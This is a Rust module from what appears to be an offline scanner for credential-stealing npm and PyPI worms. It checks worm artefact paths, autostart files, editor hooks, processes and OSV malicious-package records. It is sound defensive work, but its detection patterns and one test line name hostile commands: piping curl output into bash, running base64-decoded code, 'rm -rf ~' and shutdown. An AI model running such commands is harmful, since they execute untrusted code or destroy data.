//! Offline scan for signs of known credential-stealing worms.
//!
//! Read-only. Findings carry a place and a reason, never file contents, because
//! the files read here can hold secrets.

use std::collections::{HashMap, HashSet};
use std::fs;
use std::io::{self, Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};

use serde_json::Value;

use crate::baseline::{self, Area};
use crate::lockfile::{self, Package};
use crate::{clean, python, system};

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Level {
    /// Matches a published sign of a known worm.
    Known,
    /// Unusual or auto-running. Often legitimate, worth a look.
    Review,
}

#[derive(Debug, PartialEq, Eq)]
pub struct Finding {
    pub level: Level,
    pub place: String,
    pub reason: String,
}

#[derive(Default)]
struct Advisory {
    id: String,
    versions: HashSet<String>,
    /// Every version is malicious.
    all: bool,
    /// Has version ranges this tool does not evaluate.
    ranges: bool,
}

#[derive(Default)]
pub struct Report {
    pub findings: Vec<Finding>,
    pub errors: Vec<(String, String)>,
    /// Packages seen, by ecosystem.
    pub packages_seen: HashMap<Ecosystem, usize>,
    /// What starts by itself, for each area that was scanned.
    pub areas: Vec<Area>,
    advisories: HashMap<(Ecosystem, String), Vec<Advisory>>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum Ecosystem {
    Npm,
    PyPI,
}

impl Ecosystem {
    /// The name in OSV records.
    pub fn name(self) -> &'static str {
        match self {
            Ecosystem::Npm => "npm",
            Ecosystem::PyPI => "PyPI",
        }
    }

    fn key(self, package: &str) -> (Self, String) {
        let name = match self {
            Ecosystem::Npm => package.to_string(),
            Ecosystem::PyPI => python::normalise(package),
        };
        (self, name)
    }
}

/// Whether a package is in use, or only in a download cache.
#[derive(Clone, Copy, PartialEq)]
enum State {
    Used,
    Cached,
}

/// Files the worms create in the home folder.
const HOME_ARTEFACTS: &[(&str, &str)] = &[
    (".config/gh-token-monitor", TOKEN_MONITOR),
    (
        "Library/LaunchAgents/com.user.gh-token-monitor.plist",
        TOKEN_MONITOR,
    ),
    (
        ".config/systemd/user/gh-token-monitor.service",
        TOKEN_MONITOR,
    ),
    (
        ".config/systemd/user/kitty-monitor.service",
        "Mini Shai-Hulud background service",
    ),
    (".config/.miasma", "Miasma's own folder"),
    (
        ".config/systemd/user/miasma-monitor.service",
        "Miasma background service",
    ),
    (
        "Library/LaunchAgents/com.user.update-monitor.plist",
        "Miasma background service, runs commands from its makers",
    ),
    (".local/share/NodeJS/sync.js", "Miasma payload"),
    (
        "Library/Application Support/NodeJS/sync.js",
        "Miasma payload",
    ),
    (".config/node/sync.js", "Miasma payload"),
    (
        ".config/systemd/user/systemd-fontcached.service",
        "DirtyBlanket background service",
    ),
    (
        ".config/systemd/user/systemd-fontrenderd.service",
        "DirtyBlanket background service",
    ),
    (
        ".config/systemd/systemd-fontcached",
        "DirtyBlanket backdoor",
    ),
    (
        ".config/systemd/systemd-fontrenderd",
        "DirtyBlanket's own folder",
    ),
];

/// Names that Miasma uses but that could also belong to something else.
const HOME_LOOKALIKES: &[&str] = &[
    ".config/index.js",
    ".config/systemd/user/update-monitor.service",
    ".local/share/updater/update.py",
];
const PROJECT_LOOKALIKES: &[&str] = &[".github/setup.js", ".claude/index.js"];
const LOOKALIKE: &str = "has the name of a file that Miasma creates";
const TOKEN_MONITOR: &str = "Mini Shai-Hulud token monitor, runs a payload if a token is revoked";

/// Files the worms create in projects and packages, matched on the path's end.
const PROJECT_ARTEFACTS: &[(&str, &str)] = &[
    ("bun_environment.js", "Shai-Hulud 2.0 payload name"),
    ("setup_bun.js", "Shai-Hulud 2.0 loader name"),
    ("router_init.js", "Mini Shai-Hulud payload name"),
    (
        ".claude/router_runtime.js",
        "Mini Shai-Hulud payload, started by Claude Code",
    ),
    (
        ".claude/setup.mjs",
        "ChainDrop loader, started by Claude Code",
    ),
    (".vscode/setup.mjs", "ChainDrop loader, started by VS Code"),
    (
        ".claude/math_init.js",
        "ChainDrop payload, started from an editor",
    ),
    (
        "INJECT_PTH.pth",
        "Miasma loader, runs whenever Python starts",
    ),
    (
        ".github/workflows/shai-hulud-workflow.yml",
        "Shai-Hulud workflow",
    ),
];

/// Names that identify a worm in a script, a hook or a running process.
const KNOWN_NAMES: &[&str] = &[
    "gh-token-monitor",
    "kitty-monitor",
    "bun_environment.js",
    "setup_bun.js",
    ".claude/router_runtime.js",
    ".claude/setup.mjs",
    ".vscode/setup.mjs",
    "miasma-monitor",
    ".local/share/updater/update.py",
    ".github/setup.js",
    ".claude/math_init.js",
    "systemd-fontcached",
    "systemd-fontrenderd",
    "hellscripter/install-scripts",
];

const SHELL_FILES: &[&str] = &[
    ".zshrc",
    ".zshenv",
    ".zprofile",
    ".zlogin",
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".profile",
    ".config/fish/config.fish",
];

/// Folders whose files start automatically.
const AUTOSTART_DIRS: &[&str] = &[
    "Library/LaunchAgents",
    ".config/systemd/user",
    ".config/autostart",
];

/// The same for the whole machine. A worm needs administrator rights to add one.
const SYSTEM_AUTOSTART_DIRS: &[&str] = &[
    "/Library/LaunchAgents",
    "/Library/LaunchDaemons",
    "/etc/systemd/system",
    "/etc/xdg/autostart",
    "/etc/cron.d",
    "/etc/profile.d",
];

/// Files that can make other programs run something, or let someone in. They are
/// only compared with the saved list.
const COMPARED_FILES: &[&str] = &[".gitconfig", ".config/git/config", ".ssh/authorized_keys"];

/// Settings files of coding tools with commands that run on their own.
const HOOK_SETTINGS: &[(&str, &str)] = &[
    (".claude/settings.json", "Claude Code"),
    (".claude/settings.local.json", "Claude Code"),
    (".gemini/settings.json", "Gemini CLI"),
];

const GLOBAL_PACKAGES: &[&str] = &[
    ".npm-global/lib/node_modules",
    ".bun/install/global/node_modules",
    ".config/yarn/global",
];

/// Folders with Python installations, each with its packages in
/// `lib/python*/site-packages`.
const PYTHONS: &[&str] = &[
    ".local",
    ".pyenv/versions/*",
    ".local/share/uv/tools/*",
    ".local/share/uv/python/*",
    ".local/pipx/venvs/*",
    ".local/share/pipx/venvs/*",
    "miniconda3",
    "anaconda3",
    "miniforge3",
];

const SKIP_DIRS: &[&str] = &["target"];
const MAX_DEPTH: usize = 40;
const MAX_FILE: u64 = 64 * 1024 * 1024;

/// Read a regular file, following links. `None` if it does not exist.
pub(crate) fn read(path: &Path) -> io::Result<Option<String>> {
    let meta = match fs::metadata(path) {
        Ok(meta) => meta,
        Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(e),
    };
    if !meta.is_file() {
        return Err(io::Error::other("not a regular file"));
    }
    let mut bytes = Vec::new();
    fs::File::open(path)?
        .take(MAX_FILE + 1)
        .read_to_end(&mut bytes)?;
    if bytes.len() as u64 > MAX_FILE {
        return Err(io::Error::other("file is too large"));
    }
    Ok(Some(String::from_utf8_lossy(&bytes).into_owned()))
}

/// The last part of a file, where a wheel lists the names of its files.
fn read_end(path: &Path) -> io::Result<Vec<u8>> {
    const END: u64 = 1024 * 1024;
    let mut file = fs::File::open(path)?;
    let start = file.metadata()?.len().saturating_sub(END);
    file.seek(SeekFrom::Start(start))?;
    let mut bytes = Vec::new();
    file.take(END).read_to_end(&mut bytes)?;
    Ok(bytes)
}

/// Whether this process id still belongs to a known worm. Ids get reused.
pub(crate) fn is_worm_process(pid: &str) -> io::Result<bool> {
    let mut report = Report::default();
    report.scan_processes(&processes()?);
    let place = format!("process {pid}");
    let known = report.findings.iter().filter(|f| f.level == Level::Known);
    Ok(known.into_iter().any(|f| f.place == place))
}

/// One `pid command` line per running process.
#[cfg(target_os = "linux")]
fn processes() -> io::Result<String> {
    // Read /proc, because `ps` options differ between distributions.
    let mut listing = String::new();
    for entry in fs::read_dir("/proc")? {
        let entry = entry?;
        let pid = entry.file_name().to_string_lossy().into_owned();
        if !pid.bytes().all(|b| b.is_ascii_digit()) {
            continue;
        }
        // A process can end between listing it and reading it.
        if let Ok(command) = fs::read(entry.path().join("cmdline")) {
            let command = String::from_utf8_lossy(&command).replace(['\0', '\n'], " ");
            listing.push_str(&format!("{pid} {command}\n"));
        }
    }
    Ok(listing)
}

#[cfg(not(target_os = "linux"))]
fn processes() -> io::Result<String> {
    let out = system("ps").args(["-axo", "pid=,command="]).output()?;
    if !out.status.success() {
        return Err(io::Error::other("ps failed"));
    }
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}

/// Why a line of a script or service looks wrong, if it does.
fn suspicious(line: &str) -> Option<(Level, String)> {
    if let Some(name) = KNOWN_NAMES.iter().find(|name| line.contains(**name)) {
        return Some((Level::Known, format!("mentions {name}, used by a worm")));
    }
    let words = |list: &[&str]| list.iter().any(|w| line.contains(w));
    let into_shell = ["| sh", "|sh", "| bash", "|bash", "| zsh", "| node", "| bun"];
    let reason = if words(&["curl ", "wget "]) && words(&into_shell) {
        "downloads code and runs it"
    } else if line.contains("base64") && words(&into_shell) {
        "decodes hidden code and runs it"
    } else if line.contains("api.github.com") {
        "contacts the GitHub API automatically"
    } else if words(&["shutdown -h", "shutdown now", "rm -rf ~", "rm -rf $HOME"]) {
        "shuts down the machine or deletes files (s1ngularity added a shutdown line)"
    } else {
        return None;
    };
    Some((Level::Review, reason.to_string()))
}

/// Install scripts of Shai-Hulud 2.0 and ChainDrop.
pub(crate) fn known_install_script(script: &str) -> bool {
    script.contains("setup_bun.js") || script.trim() == "node setup.mjs"
}

impl Report {
    pub fn advisory_count(&self, ecosystem: Ecosystem) -> usize {
        let of_this = self.advisories.iter().filter(|(key, _)| key.0 == ecosystem);
        of_this.map(|(_, records)| records.len()).sum()
    }

    fn add(&mut self, level: Level, place: impl ToString, reason: impl Into<String>) {
        let finding = Finding {
            level,
            place: place.to_string(),
            // Package names and versions come from scanned files.
            reason: clean(&reason.into()),
        };
        if !self.findings.contains(&finding) {
            self.findings.push(finding);
        }
    }

    fn error(&mut self, place: impl ToString, why: impl ToString) {
        self.errors.push((place.to_string(), why.to_string()));
    }

    fn read(&mut self, path: &Path) -> Option<String> {
        read(path).unwrap_or_else(|e| {
            self.error(path.display(), e);
            None
        })
    }

    /// Children of a folder in name order. A missing folder has none.
    fn list(&mut self, dir: &Path) -> Vec<PathBuf> {
        let entries = match fs::read_dir(dir) {
            Ok(entries) => entries,
            Err(e) if e.kind() == io::ErrorKind::NotFound => return Vec::new(),
            Err(e) => {
                self.error(dir.display(), e);
                return Vec::new();
            }
        };
        let mut paths = Vec::new();
        for entry in entries {
            match entry {
                Ok(entry) => paths.push(entry.path()),
                Err(e) => self.error(dir.display(), e),
            }
        }
        paths.sort();
        paths
    }

    fn scan_script(&mut self, place: &str, text: &str) {
        for (number, line) in text.lines().enumerate() {
            if line.trim_start().starts_with('#') {
                continue;
            }
            if let Some((level, reason)) = suspicious(line) {
                self.add(level, format!("{place}:{}", number + 1), reason);
            }
        }
    }

    fn scan_script_file(&mut self, path: &Path) {
        if let Some(text) = self.read(path) {
            self.scan_script(&path.display().to_string(), &text);
        }
    }

    /// Remember something that starts by itself, for the saved list.
    fn note(&mut self, path: &Path, text: Option<&str>) {
        // Packages bring their own settings, which nothing starts.
        if in_node_modules(path) {
            return;
        }
        if let Some(area) = self.areas.last_mut() {
            area.note(path, text.map(baseline::hash));
        }
    }

    /// Scan a script that starts by itself, and note it for the saved list.
    fn scan_autostart_file(&mut self, path: &Path) {
        let text = self.read(path);
        if let Some(text) = &text {
            self.scan_script(&path.display().to_string(), text);
        }
        if text.is_some() || fs::symlink_metadata(path).is_ok() {
            self.note(path, text.as_deref());
        }
    }

    /// Files in a folder and one level below it. systemd also starts what is in
    /// folders such as `default.target.wants` and `name.service.d`.
    fn scan_autostart_dir(&mut self, dir: &Path) {
        for path in self.list(dir) {
            if !path.is_dir() {
                self.scan_autostart_file(&path);
            } else if !path.is_symlink() {
                for path in self.list(&path) {
                    if !path.is_dir() {
                        self.scan_autostart_file(&path);
                    }
                }
            }
        }
    }

    pub fn scan_home(&mut self, home: &Path) {
        self.areas.push(Area::new("home folder", home));
        for (rel, reason) in HOME_ARTEFACTS {
            let path = home.join(rel);
            match fs::symlink_metadata(&path) {
                Ok(_) => self.add(Level::Known, path.display(), *reason),
                Err(e) if e.kind() == io::ErrorKind::NotFound => {}
                Err(e) => self.error(path.display(), e),
            }
        }
        for rel in HOME_LOOKALIKES {
            let path = home.join(rel);
            if path.is_file() {
                self.add(Level::Review, path.display(), LOOKALIKE);
            }
        }
        for rel in SHELL_FILES {
            self.scan_autostart_file(&home.join(rel));
        }
        for rel in COMPARED_FILES {
            let path = home.join(rel);
            if let Some(text) = self.read(&path) {
                self.note(&path, Some(&text));
            }
        }
        for rel in AUTOSTART_DIRS {
            self.scan_autostart_dir(&home.join(rel));
        }
        for (file, tool) in HOOK_SETTINGS {
            self.scan_hooks(&home.join(file), tool, false);
        }
        for rel in GLOBAL_PACKAGES {
            self.walk(&home.join(rel), 0);
        }
        for version in self.list(&home.join(".nvm/versions/node")) {
            self.walk(&version.join("lib/node_modules"), 0);
        }
        for rel in PYTHONS {
            match rel.strip_suffix("/*") {
                Some(parent) => {
                    for dir in self.list(&home.join(parent)) {
                        self.scan_python(&dir);
                    }
                }
                None => self.scan_python(&home.join(rel)),
            }
        }
        // Python's own user folder on macOS.
        for version in self.list(&home.join("Library/Python")) {
            self.scan_python(&version);
        }
        self.scan_caches(home);
    }

    /// Installed packages of one Python installation.
    fn scan_python(&mut self, root: &Path) {
        if !root.is_dir() {
            return;
        }
        for lib in self.list(&root.join("lib")) {
            if lib
                .file_name()
                .is_some_and(|n| n.to_string_lossy().starts_with("python"))
            {
                self.walk(&lib.join("site-packages"), 0);
                // Debian and Ubuntu use this name for system packages.
                self.walk(&lib.join("dist-packages"), 0);
            }
        }
    }

    /// Packages that package managers have downloaded. This shows that a
    /// package was fetched, not that it was installed or ran.
    fn scan_caches(&mut self, home: &Path) {
        self.scan_npm_cache(&home.join(".npm/_cacache/index-v5"));
        for run in self.list(&home.join(".npm/_npx")) {
            self.walk(&run.join("node_modules"), 0);
        }
        for cache in ["Library/Caches/Yarn/v6", ".cache/yarn/v6"] {
            for entry in self.list(&home.join(cache)) {
                self.scan_unpacked(&entry.join("node_modules"));
            }
        }
        self.scan_yarn_archives(&home.join(".yarn/berry/cache"));
        for store in [
            "Library/pnpm/store",
            ".local/share/pnpm/store",
            ".pnpm-store",
        ] {
            for version in self.list(&home.join(store)) {
                self.scan_pnpm_store(&version);
            }
        }
        self.scan_unpacked(&home.join(".bun/install/cache"));
        for cache in ["Library/Caches/pip", ".cache/pip"] {
            for folder in ["http-v2", "http"] {
                self.scan_pip_cache(&home.join(cache).join(folder));
            }
        }
        for cache in [".cache/uv", "Library/Caches/uv"] {
            for archive in self.list(&home.join(cache).join("archive-v0")) {
                if !archive.is_dir() {
                    continue;
                }
                for path in self.list(&archive) {
                    self.check_installed(&path, State::Cached);
                }
            }
        }
    }

    /// Every file below a cache folder. Links are not followed.
    fn cache_files(&mut self, dir: &Path) -> Vec<PathBuf> {
        let mut files = Vec::new();
        let mut folders = vec![dir.to_path_buf()];
        while let Some(folder) = folders.pop() {
            for path in self.list(&folder) {
                match fs::symlink_metadata(&path) {
                    Ok(meta) if meta.is_dir() => folders.push(path),
                    Ok(meta) if meta.is_file() => files.push(path),
                    Ok(_) => {}
                    Err(e) => self.error(path.display(), e),
                }
            }
        }
        files
    }

    fn scan_npm_cache(&mut self, index: &Path) {
        for path in self.cache_files(index) {
            for (name, version) in lockfile::npm_cache(&self.read(&path).unwrap_or_default()) {
                self.check_package(&path, Ecosystem::Npm, &name, &version, State::Cached);
            }
        }
    }

    /// Unpacked packages directly in `dir`, or one level down in a scope.
    fn scan_unpacked(&mut self, dir: &Path) {
        for path in self.list(dir) {
            let name = path.file_name().unwrap_or_default().to_string_lossy();
            // Bun links each version from a folder named after the package.
            if path.is_symlink() || !path.is_dir() {
                continue;
            }
            if name.starts_with('@') && !name[1..].contains('@') {
                self.scan_unpacked(&path);
            } else {
                self.check_cached_manifest(&path.join("package.json"));
            }
        }
    }

    /// A JSON file with the name and version of one cached npm package.
    fn check_cached_manifest(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        let Ok(manifest) = serde_json::from_str::<Value>(&text) else {
            return self.error(path.display(), "not valid JSON");
        };
        if let (Some(name), Some(version)) =
            (manifest["name"].as_str(), manifest["version"].as_str())
        {
            self.check_package(path, Ecosystem::Npm, name, version, State::Cached);
        }
    }

    /// Yarn 2 and later keep one zip file per package.
    fn scan_yarn_archives(&mut self, dir: &Path) {
        for path in self.list(dir) {
            let file = path.file_name().unwrap_or_default().to_string_lossy();
            if !file.ends_with(".zip") {
                continue;
            }
            match read_end(&path) {
                Ok(bytes) => {
                    if let Some((name, version)) = lockfile::yarn_archive(&file, &bytes) {
                        self.check_package(&path, Ecosystem::Npm, &name, &version, State::Cached);
                    }
                }
                Err(e) => self.error(path.display(), e),
            }
        }
    }

    /// Up to version 10, pnpm keeps one JSON file per package beside the package
    /// contents. Version 11 has a database instead.
    fn scan_pnpm_store(&mut self, dir: &Path) {
        let database = dir.join("index.db");
        if database.exists() {
            return self.scan_pnpm_database(&database);
        }
        // Version 10 has a folder for these files, older ones mix them in.
        let index = dir.join("index");
        let folder = if index.is_dir() {
            index
        } else {
            dir.join("files")
        };
        for path in self.cache_files(&folder) {
            if path.extension().is_some_and(|e| e == "json") {
                self.check_cached_manifest(&path);
            }
        }
    }

    /// Uses the system's own sqlite3, which never writes to the store this way.
    fn scan_pnpm_database(&mut self, path: &Path) {
        let mut address = String::from("file:");
        for byte in path.to_string_lossy().bytes() {
            match byte {
                b'/' | b'.' | b'-' | b'_' => address.push(byte as char),
                _ if byte.is_ascii_alphanumeric() => address.push(byte as char),
                _ => address.push_str(&format!("%{byte:02X}")),
            }
        }
        address.push_str("?immutable=1");
        let out = system("sqlite3")
            // Without -init, sqlite3 runs commands from ~/.sqliterc.
            .args(["-batch", "-init", "/dev/null", "-readonly"])
            .arg(address)
            .arg("SELECT key FROM package_index")
            .output();
        match out {
            Ok(out) if out.status.success() => {
                for line in String::from_utf8_lossy(&out.stdout).lines() {
                    if let Some((name, version)) = lockfile::pnpm_key(line) {
                        self.check_package(path, Ecosystem::Npm, &name, &version, State::Cached);
                    }
                }
            }
            Ok(_) => self.error(path.display(), "sqlite3 could not read this pnpm store"),
            Err(e) if e.kind() == io::ErrorKind::NotFound => {
                self.error(path.display(), "reading this pnpm store needs sqlite3");
            }
            Err(e) => self.error(path.display(), e),
        }
        // Packages that pnpm has not moved into the database itself yet.
        let recent = path.with_file_name("index.db-wal");
        if fs::metadata(&recent).is_ok_and(|meta| meta.len() > 0) {
            let why = "newest packages not checked, because pnpm has not finished saving them";
            self.error(recent.display(), why);
        }
    }

    fn scan_pip_cache(&mut self, dir: &Path) {
        for path in self.cache_files(dir) {
            match read_end(&path) {
                Ok(bytes) => {
                    if let Some((name, version)) = python::wheel(&bytes) {
                        let pypi = Ecosystem::PyPI;
                        self.check_package(&path, pypi, &name, &version, State::Cached);
                    }
                }
                Err(e) => self.error(path.display(), e),
            }
        }
    }

    /// An installed Python package is known by the name of its metadata folder.
    fn check_installed(&mut self, path: &Path, state: State) {
        let name = path.file_name().unwrap_or_default().to_string_lossy();
        if let Some((name, version)) = python::installed(&name) {
            self.check_package(path, Ecosystem::PyPI, &name, &version, state);
        }
    }

    /// Live state of this machine: crontab, running processes, linger and
    /// system-wide npm packages.
    pub fn scan_system(&mut self) {
        if cfg!(windows) {
            self.error("system state", "not supported on Windows");
            return;
        }
        self.areas.push(Area::new("system", Path::new("/")));
        for dir in SYSTEM_AUTOSTART_DIRS {
            self.scan_autostart_dir(Path::new(dir));
        }
        match system("crontab").arg("-l").output() {
            // A failure normally means "no crontab for this user".
            Ok(out) if out.status.success() => {
                let text = String::from_utf8_lossy(&out.stdout);
                self.scan_script("crontab", &text);
                self.note(Path::new(baseline::CRONTAB), Some(&text));
            }
            // The second wording is BusyBox's, used by Alpine Linux.
            Ok(out)
                if ["no crontab", "No such file"]
                    .iter()
                    .any(|text| String::from_utf8_lossy(&out.stderr).contains(text)) => {}
            Ok(_) => self.error("crontab", "crontab -l failed"),
            // Not installed, so there is no crontab to check.
            Err(e) if e.kind() == io::ErrorKind::NotFound => {}
            Err(e) => self.error("crontab", e),
        }
        match processes() {
            Ok(listing) => self.scan_processes(&listing),
            Err(e) => self.error("running processes", e),
        }
        if cfg!(target_os = "linux") {
            if let Some(user) = std::env::var_os("USER") {
                let path = Path::new("/var/lib/systemd/linger").join(user);
                if path.exists() {
                    let reason = "your services keep running after you log out";
                    self.add(Level::Review, path.display(), reason);
                }
            }
        }
        for dir in [
            "/opt/homebrew/lib/node_modules",
            "/usr/local/lib/node_modules",
        ] {
            self.walk(Path::new(dir), 0);
        }
        for root in ["/opt/homebrew", "/usr/local", "/usr"] {
            self.scan_python(Path::new(root));
        }
    }

    /// Command lines can contain secrets, so only the process id is reported.
    fn scan_processes(&mut self, listing: &str) {
        for line in listing.lines() {
            let Some((pid, command)) = line.trim_start().split_once(' ') else {
                continue;
            };
            for name in KNOWN_NAMES {
                let Some((before, _)) = command.split_once(name) else {
                    continue;
                };
                // The text of `sh -c` can mention a name without running it. If it
                // does run it, that is a process of its own.
                let (level, reason) = if before.contains(" -c ") {
                    (
                        Level::Review,
                        format!("a shell command that mentions {name}"),
                    )
                } else {
                    (Level::Known, format!("running {name}, used by a worm"))
                };
                self.add(level, format!("process {pid}"), reason);
                break;
            }
        }
    }

    pub fn scan_projects(&mut self, root: &Path) {
        // The full path, so that the same folder is recognised next time.
        let name = fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf());
        self.areas.push(Area::new(name.display().to_string(), root));
        self.walk(root, 0);
    }

    fn walk(&mut self, dir: &Path, depth: usize) {
        if depth > MAX_DEPTH {
            return self.error(dir.display(), "too many nested folders");
        }
        for path in self.list(dir) {
            // Never follow links out of the chosen folder.
            let meta = match fs::symlink_metadata(&path) {
                Ok(meta) => meta,
                Err(e) => {
                    self.error(path.display(), e);
                    continue;
                }
            };
            let name = path
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            self.check_installed(&path, State::Used);
            if meta.is_dir() {
                if name == ".git" {
                    self.scan_git_hooks(&path.join("hooks"));
                } else if !SKIP_DIRS.contains(&name.as_str()) || in_node_modules(&path) {
                    self.walk(&path, depth + 1);
                }
                continue;
            }
            for (end, reason) in PROJECT_ARTEFACTS {
                if path.ends_with(end) {
                    self.add(Level::Known, path.display(), *reason);
                }
            }
            if !meta.is_file() {
                continue;
            }
            if PROJECT_LOOKALIKES.iter().any(|end| path.ends_with(end)) {
                self.add(Level::Review, path.display(), LOOKALIKE);
            }
            let hooks = HOOK_SETTINGS.iter().find(|(end, _)| path.ends_with(end));
            if let Some((_, tool)) = hooks {
                self.scan_hooks(&path, tool, true);
            } else if name.ends_with(".mdc") {
                self.scan_script_file(&path);
            } else if name == "binding.gyp" {
                self.scan_binding(&path);
            } else if path.ends_with(".vscode/tasks.json") {
                self.scan_vscode_tasks(&path);
            } else if lockfile::is_lockfile(&name) {
                self.scan_lockfile(&path, &name, Ecosystem::Npm, lockfile::parse);
            } else if python::is_lockfile(&name) {
                self.scan_lockfile(&path, &name, Ecosystem::PyPI, python::parse);
            } else if name == "package.json" {
                self.scan_manifest(&path);
            }
        }
    }

    fn scan_git_hooks(&mut self, dir: &Path) {
        for path in self.list(dir) {
            if path.extension().map_or(true, |e| e != "sample") && !path.is_dir() {
                self.scan_autostart_file(&path);
            }
        }
    }

    /// Hooks in a project run code just because the project was opened, so a
    /// session-start hook there is always worth a look.
    fn scan_hooks(&mut self, path: &Path, tool: &str, in_project: bool) {
        let Some(text) = self.read(path) else { return };
        let place = path.display().to_string();
        let Ok(settings) = serde_json::from_str::<Value>(&text) else {
            return self.error(place, "not valid JSON");
        };
        if settings["hooks"].as_object().is_some_and(|h| !h.is_empty()) {
            // Only the hooks, because other settings change often.
            self.note(path, Some(&settings["hooks"].to_string()));
        }
        for (event, groups) in settings["hooks"].as_object().into_iter().flatten() {
            let hooks = groups.as_array().into_iter().flatten();
            for hook in hooks.flat_map(|g| g["hooks"].as_array().into_iter().flatten()) {
                let command = hook["command"].as_str().unwrap_or("");
                if let Some((level, reason)) = suspicious(command) {
                    self.add(level, &place, format!("{event} hook {reason}"));
                } else if in_project && event == "SessionStart" {
                    let reason = format!("runs a command when {tool} opens this project");
                    self.add(Level::Review, &place, reason);
                }
            }
        }
    }

    /// npm runs commands in binding.gyp even with --ignore-scripts. Real ones print
    /// a path, and never run the package's own index.js.
    fn scan_binding(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        if text.contains("<!(node index.js") {
            let reason = "runs the package when it is installed, like Miasma";
            self.add(Level::Known, path.display(), reason);
        }
    }

    /// tasks.json may contain comments, so it is matched as text.
    fn scan_vscode_tasks(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        let place = path.display().to_string();
        self.scan_script(&place, &text);
        if text.contains("\"folderOpen\"") {
            self.note(path, Some(&text));
            let reason = "runs a command when VS Code opens this folder";
            self.add(Level::Review, place, reason);
        }
    }

    fn scan_lockfile(
        &mut self,
        path: &Path,
        name: &str,
        ecosystem: Ecosystem,
        parse: fn(&str, &str) -> Result<Vec<Package>, &'static str>,
    ) {
        let Some(text) = self.read(path) else { return };
        match parse(name, &text) {
            Ok(packages) => {
                for (package, version) in packages {
                    self.check_package(path, ecosystem, &package, &version, State::Used);
                }
            }
            Err(why) => self.error(path.display(), why),
        }
    }

    fn scan_manifest(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        // Packages ship broken package.json files as test data, so skip those.
        let Ok(manifest) = serde_json::from_str::<Value>(&text) else {
            return;
        };
        for event in ["preinstall", "install", "postinstall"] {
            let script = manifest["scripts"][event].as_str().unwrap_or("");
            if known_install_script(script) {
                let reason = format!("{event} script matches Shai-Hulud 2.0 or ChainDrop");
                self.add(Level::Known, path.display(), reason);
            }
        }
        if in_node_modules(path) {
            if let (Some(name), Some(version)) =
                (manifest["name"].as_str(), manifest["version"].as_str())
            {
                self.check_package(path, Ecosystem::Npm, name, version, State::Used);
            }
        }
    }

    fn check_package(
        &mut self,
        path: &Path,
        ecosystem: Ecosystem,
        name: &str,
        version: &str,
        state: State,
    ) {
        *self.packages_seen.entry(ecosystem).or_default() += 1;
        let mut hits = Vec::new();
        let key = ecosystem.key(name);
        for advisory in self.advisories.get(&key).into_iter().flatten() {
            let bad = advisory.all || advisory.versions.contains(version);
            if bad && state == State::Cached {
                hits.push((
                    Level::Review,
                    format!(
                        "{name} {version} is malicious ({}) and was downloaded to this cache. \
                         Find out if it was installed",
                        advisory.id
                    ),
                ));
            } else if bad {
                hits.push((
                    Level::Known,
                    format!("{name} {version} is malicious ({})", advisory.id),
                ));
            } else if advisory.ranges {
                hits.push((
                    Level::Review,
                    format!(
                        "{name} {version}: compare with the versions in {}",
                        advisory.id
                    ),
                ));
            }
        }
        for (level, reason) in hits {
            self.add(level, path.display(), reason);
        }
    }

    /// Load OSV records (https://osv.dev) for malicious npm and PyPI packages.
    pub fn load_advisories(&mut self, dir: &Path) {
        for path in self.list(dir) {
            if path.is_dir() {
                self.load_advisories(&path);
                continue;
            }
            let name = path.file_name().unwrap_or_default().to_string_lossy();
            if !name.starts_with("MAL-") || !name.ends_with(".json") {
                continue;
            }
            let Some(text) = self.read(&path) else {
                continue;
            };
            match serde_json::from_str::<Value>(&text) {
                Ok(record) => self.add_advisory(&record),
                Err(_) => self.error(path.display(), "not valid JSON"),
            }
        }
    }

    fn add_advisory(&mut self, record: &Value) {
        if record["withdrawn"].is_string() {
            return;
        }
        for affected in record["affected"].as_array().into_iter().flatten() {
            let package = &affected["package"];
            let ecosystem = match package["ecosystem"].as_str() {
                Some("npm") => Ecosystem::Npm,
                Some("PyPI") => Ecosystem::PyPI,
                _ => continue,
            };
            let Some(name) = package["name"].as_str() else {
                continue;
            };
            let mut advisory = Advisory {
                id: record["id"].as_str().unwrap_or("unknown id").to_string(),
                ..Advisory::default()
            };
            for version in affected["versions"].as_array().into_iter().flatten() {
                advisory
                    .versions
                    .extend(version.as_str().map(str::to_string));
            }
            for range in affected["ranges"].as_array().into_iter().flatten() {
                let events = range["events"].as_array().map_or(&[][..], Vec::as_slice);
                if events.len() == 1 && events[0]["introduced"] == "0" {
                    advisory.all = true;
                } else {
                    // An explicit version list is the complete answer.
                    advisory.ranges |= advisory.versions.is_empty();
                }
            }
            self.advisories
                .entry(ecosystem.key(name))
                .or_default()
                .push(advisory);
        }
    }
}

fn in_node_modules(path: &Path) -> bool {
    path.components().any(|c| c.as_os_str() == "node_modules")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn processes_are_reported_without_their_command_line() {
        let mut report = Report::default();
        report.scan_processes("  42 /bin/sh gh-token-monitor.sh TOKEN-VALUE\n  43 /bin/zsh\n");
        assert_eq!(report.findings.len(), 1);
        assert_eq!(report.findings[0].place, "process 42");
        assert!(!format!("{:?}", report.findings).contains("TOKEN-VALUE"));
    }

    #[test]
    fn a_shell_that_only_mentions_a_worm_is_not_a_known_sign() {
        let mut report = Report::default();
        report.scan_processes("42 /bin/zsh -c grep gh-token-monitor notes.txt\n");
        assert_eq!(report.findings[0].level, Level::Review);
    }

    #[test]
    fn lists_running_processes() {
        let listing = processes().unwrap();
        let own = format!("{} ", std::process::id());
        assert!(listing.lines().any(|l| l.trim_start().starts_with(&own)));
    }

    #[test]
    fn ordinary_lines_are_not_suspicious() {
        for line in [
            "eval \"$(brew shellenv)\"",
            "export PATH=$HOME/bin:$PATH",
            "curl -O https://example.com/file",
        ] {
            assert_eq!(suspicious(line), None, "{line}");
        }
        assert!(suspicious("curl -s https://example.com/x | bash").is_some());
    }
